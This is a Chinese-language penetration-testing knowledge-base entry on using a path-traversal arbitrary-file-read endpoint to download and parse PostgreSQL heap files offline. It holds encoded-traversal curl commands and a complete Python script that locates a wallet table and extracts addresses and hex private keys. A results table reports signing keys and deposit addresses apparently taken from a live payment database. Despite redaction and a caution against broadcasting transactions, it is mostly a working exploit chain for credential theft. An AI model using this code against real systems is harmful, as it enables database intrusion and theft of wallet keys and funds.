# 任意文件读 → 离线解析 PostgreSQL 堆文件（DB 不运行也能取数）

> 适用：已拿到任意文件读（路径穿越 / 任意下载 / LFI / 备份可读），但 PostgreSQL 服务没起、
> 5432 不通或 pg_hba/SSL 拒握手，`psql` 取不到任何表。
> 结论：**堆文件就是普通文件，数据库不运行一样能读**，只要知道 `relfilenode`。
> 同类端点背景见知识库另一条：白标 Next.js `/api/upload/[filename]` 路径穿越（本条目只讲离线取数这一段）。

## 0. 原理与文件布局

```
PGDATA/
├── global/1262                 # pg_database（共享目录，所有库的 oid/datname）
├── base/<db_oid>/
│   ├── 1259                    # 该库的 pg_class（表名 → relfilenode）
│   ├── <relfilenode>           # 普通表的堆文件（每页 8192B；>1GB 切 .1 .2 段）
│   ├── <relfilenode>_fsm       # 空闲空间映射（不是数据）
│   ├── <relfilenode>_vm        # 可见性映射（不是数据）
│   └── <relfilenode>_init      # 未日志化表初始化 fork（不是数据）
└── base/<db_oid>/<toast_relfilenode>   # 对应表的 TOAST 大值（长 bytea/text 存在这）
```

关键点：
- 表数据 = `base/<db_oid>/<relfilenode>` 裸文件；`pg_class.relfilenode` 在 **VACUUM FULL / REINDEX / TRUNCATE 后可能变化**，每次都要现读。
- 该系统目录本身也有 `relfilenode`（1259 等是 bootstrap 固定值），可直接按文件名读。
- 小端机器（x86/arm）上所有多字节整数都是 little-endian。
- 只有 **读**：删除/更新留下的死元组仍在页内，需要按 `xmax` 过滤。

## 1. 请求（以 `GET /api/upload/..%2f` 原语为例）

```bash
# 本机有系统代理时必须 --noproxy '*'，否则请求被本地代理接管
B=http://<IP>:3001
# ../ 的斜杠要写成 %2f；层数 = 从 cwd 到 / 的深度（cwd=/var/www/html/<app> 实测 5 层）
P='..%2f..%2f..%2f..%2f..%2f'

# ① 库清单：pg_database
curl --noproxy '*' -sS -o pg_database.bin -w '%{http_code} %{size_download}\n' \
  "$B/api/upload/${P}var%2flib%2fpostgresql%2f16%2fmain%2fglobal%2f1262"

# ② 目标库 pg_class（拿到 relfilenode / reltoastrelid）
curl --noproxy '*' -sS -o pg_class.bin -w '%{http_code} %{size_download}\n' \
  "$B/api/upload/${P}var%2flib%2fpostgresql%2f16%2fmain%2fbase%2f<DBOID>%2f1259"

# ③ 目标表堆文件（每页 8192B，可能多页；>1GB 时还有 .1/.2，逐个抓）
curl --noproxy '*' -sS -o tbl.bin -w '%{http_code} %{size_download}\n' \
  "$B/api/upload/${P}var%2flib%2fpostgresql%2f16%2fmain%2fbase%2f<DBOID>%2f<RELFILENODE>"
```

判据：`200` + `size_download` 为 8192 的整数倍（堆文件）或 139264 这类页对齐值（pg_class 多页）；
用 `package.json` 之类已知文件做阳性对照，排除「200 但回落 SPA HTML」。

## 2. 解析脚本（仅标准库，可直接改目标）

```python
#!/usr/bin/env python3
import re, struct, urllib.request

BASE = "http://<IP>:3001"
TRAV = "..%2f..%2f..%2f..%2f..%2f"          # 5 层，按部署深度调
ROOT = "/var/lib/postgresql/16/main"

def get(fspath):
    url = f"{BASE}/api/upload/{TRAV}" + fspath.replace("/", "%2f")
    req = urllib.request.Request(url, headers={"User-Agent": "curl/8"})
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 禁环境代理
    return op.open(req, timeout=20).read()

# ---------- 页 / 元组 ----------
def tuples(page):
    """遍历一个 8KB 页，返回活行的原始 tuple 字节。"""
    if len(page) != 8192:
        return []
    lower = struct.unpack_from("<H", page, 12)[0]     # pd_lower：ItemId 数组末尾
    out = []
    for p in range(24, lower, 4):                     # PageHeaderData = 24B
        item = struct.unpack_from("<I", page, p)[0]
        off   = item & 0x7FFF                         # lp_off  15bit
        flags = (item >> 15) & 0x3                    # lp_flags 2bit：1=LP_NORMAL
        ln    = item >> 17                            # lp_len  15bit
        if flags != 1 or ln < 23:
            continue
        out.append(page[off:off + ln])
    return out

def tup_hdr(t):
    xmin, xmax = struct.unpack_from("<II", t, 0)
    infomask   = struct.unpack_from("<H", t, 20)[0]
    hoff       = t[22]
    return xmin, xmax, infomask, hoff

FIXED = {"oid": 4, "xid": 4, "int4": 4, "float4": 4, "int2": 2,
         "char": 1, "bool": 1, "name": 64, "aclitem": 12}

def read_attrs(t, types):
    """按列类型顺序解析元组数据区。null 位图 PG 约定：bit=1 表示该列存在（非 NULL）。"""
    xmin, xmax, infomask, hoff = tup_hdr(t)
    hasnull = bool(infomask & 0x0001)                 # HEAP_HASNULL
    bits = t[23:hoff] if hasnull else b""
    def isnull(i):
        return hasnull and not (bits[i >> 3] & (1 << (i & 7)))   # 注意取反
    p, vals = hoff, []
    for i, ty in enumerate(types):
        if isnull(i):
            vals.append(None); continue
        if ty in FIXED:
            n = FIXED[ty]; vals.append(t[p:p + n]); p += n
        elif ty == "varlena":
            h = t[p]
            if h & 0x01:                               # 1B 短头：len = h>>1
                n = (h >> 1) & 0x7F; vals.append(t[p + 1:p + 1 + n]); p += 1 + n
            else:
                w = struct.unpack_from("<I", t, p)[0]
                if w & 0x80000000:                     # 外部 TOAST 指针
                    vals.append(("TOAST", w)); p += 20 # 需再读 reltoastrelid 文件
                else:
                    n = w & 0x3FFFFFFF; vals.append(t[p + 4:p + 4 + n]); p += 4 + n
        else:
            raise ValueError(ty)
    return vals

# ---------- 1) pg_database：datname -> oid ----------
def find_db(page, name="<PG_DB>"):
    for t in tuples(page):
        v = read_attrs(t, ["oid", "name"])
        if v[0] and v[1] and v[1].rstrip(b"\x00").decode(errors="ignore") == name:
            return struct.unpack("<I", v[0])[0]
    return None

# ---------- 2) pg_class：relname -> relfilenode / reltoastrelid ----------
# PG16 pg_class 前 13 列顺序（止于 reltoastrelid）；换大版本必须按 pg_attribute 核对
PGC_TYPES = ["oid", "name", "oid", "oid", "oid", "oid", "oid",
             "oid", "oid", "int4", "float4", "int4", "oid"]

def find_rel(page, relname):
    for t in tuples(page):
        v = read_attrs(t, PGC_TYPES)
        if v[1] and v[1].rstrip(b"\x00").decode(errors="ignore") == relname:
            fn = struct.unpack("<I", v[7])[0] if v[7] else 0
            toast = struct.unpack("<I", v[12])[0] if v[12] else 0
            return fn, toast
    return None, None

# ---------- 3) 取数 ----------
HEX40 = re.compile(rb"0x[0-9a-fA-F]{40}")
HEX64 = re.compile(rb"(?<![0-9a-fA-F])[0-9a-fA-F]{64}(?![0-9a-fA-F])")

if __name__ == "__main__":
    dboid = find_db(get(f"{ROOT}/global/1262"))
    print("db oid =", dboid)

    pgclass = get(f"{ROOT}/base/{dboid}/1259")
    fn, toast = find_rel(pgclass, "withdraw_wallet")
    print("withdraw_wallet relfilenode =", fn, "toast =", toast)

    data = get(f"{ROOT}/base/{dboid}/{fn}")
    for t in tuples(data):
        xmin, xmax, infomask, hoff = tup_hdr(t)
        if xmax != 0 and not (infomask & 0x0800):   # 0x0800 = HEAP_XMAX_INVALID
            continue                                 # 已删除/被更新
        addrs = [m.group().decode() for m in HEX40.finditer(t)]
        keys  = [m.group().decode() for m in HEX64.finditer(t)]
        print("tuple xmin=%d xmax=%d addr=%s pk=%s" % (xmin, xmax, addrs, keys))
```

## 3. 本例实测结果（PG16 / db=`<PG_DB>` / oid=16389）

| 步骤 | 请求 | 回显 |
|---|---|---|
| 库清单 | `global/1262` | 200；`datname=<PG_DB>`，oid=16389 |
| 表清单 | `base/16389/1259` | 200 / 139264B；661 条 relation |
| 钱包表 | `base/16389/16791` | 200 / 8192B；2 条 `xmax=0` 活元组 |
| 凭据表 | `base/16389/16396`（toast 16399） | 200；`account_sign_pk`、`withdraw_be_contract_address`、`infura_url` 等（长字段在 TOAST，需读 16399） |
| 充值表 | `base/16389/16534` | 200；各链充值收款地址，可与链上流水交叉核对规模 |

钱包表两条活元组里稳定出现：
```
0x<40hex 地址> … <64hex 私钥>
0x<40hex 地址> … <64hex 私钥>
```
> 私钥一律 `<REDACTED>` 入库，不在正文/报告留原文；地址也做截断。
> 与源码对照：`controller/balanceController.js`（同原语可直接读）中
> `web3.eth.accounts.signTransaction(tx, getWithdrawWallet.rows[0].wallet_pk)`
> → `sendSignedTransaction(signedTx.rawTransaction)`，且 `tx.to = withdraw_be_contract_address`，
> 证明读到的 `wallet_pk` 即提现签名私钥，等同资金控制面。

## 4. 判据（怎么算成功）

1. 堆文件 200 且长度为 8192 的整数倍（或已知页对齐大小）；
2. 页内 ItemId 的 `lp_flags==1`、`lp_len>23`、`lp_off + lp_len <= 8192` 全部自洽；
3. 元组头 `hoff` 落在 23..lp_len，`xmin/xmax` 为合理事务号；
4. 按列类型顺序解析后，字符串列得到可读 ASCII、OID 列落在 pg_class 已知范围；
5. 目标表出现业务语义字段（`wallet_address`/`wallet_pk`/`account_sign_pk`）且与源码引用列名一致；
6. 交叉验证：`depositb` 地址能在链上浏览器查到真实流水 → 证明取到的是线上真库而非测试残留。

## 5. 失败原因速查

| 现象 | 原因 / 处置 |
|---|---|
| 404 | relfilenode 过期（VACUUM FULL/REINDEX/TRUNCATE 会换）；重读 `base/<oid>/1259` |
| 200 但全 0 | 空表/稀疏页/取到 `_fsm` `_vm` `_init` fork；堆就是裸 relfilenode 文件名 |
| 全列解析成 NULL 或全乱 | null 位图弄反了：PG 是 **bit=1 表示存在**，不是 NULL |
| 只拿到前半段字段 | 长 bytea/text 在 TOAST：读 `pg_class.reltoastrelid` 对应文件，按 chunk_id 拼接 |
| 大表只读到前 1GB | 有 `.1` `.2` 分段，逐个抓再按段序拼接 |
| pg_class 解析出的表名乱码 | 主版本列序不同（如 PG12/16 有差异）；先读 `pg_attribute` 或按版本核 13 列偏移 |
| 事务号/长度明显离谱 | 大端机器或取错文件；页头 `pd_pagesize_version` 低 8 位应为 8KB |
| TLS/代理干扰 | 一律 `--noproxy '*'`；Python 设 `ProxyHandler({})` |
| 拿到私钥但广播失败 | 只证明「读得到」，到账还需链上校验、gas 与合约 ABI；**不要在生产广播** |

## 6. 影响与边界

- 这一原语把「DB 服务不可用」降级为「磁盘可读」：只要任意文件读能到 PGDATA，读写权限内的所有表都能离线还原。
- 对支付/钱包类库：可直接拿到热钱包私钥、签名密钥、合约地址、充值地址，等于资金控制面失陷。
- 边界：**取到私钥 ≠ 已到账**。未做链上校验、未广播、未落地的，必须如实记为「未成功」并写清卡点。
- 处置建议：只读取证，不在生产签名/广播；私钥、口令、助记词统一脱敏后再入库或写报告。

## 7. 与同类条目的关系

- 端点侧（`/api/upload/[filename]` 穿越、默认 JWT、.env、宿主级读取）见知识库 `digidice-api-upload-filename-traversal-env-db-leak`（id=1104）。
- 本条目补的是它缺的一步：**该条目里 PG 握手被断、未取到任何表**，而用「直接读堆文件」可以把表数据与私钥完整捞出来。
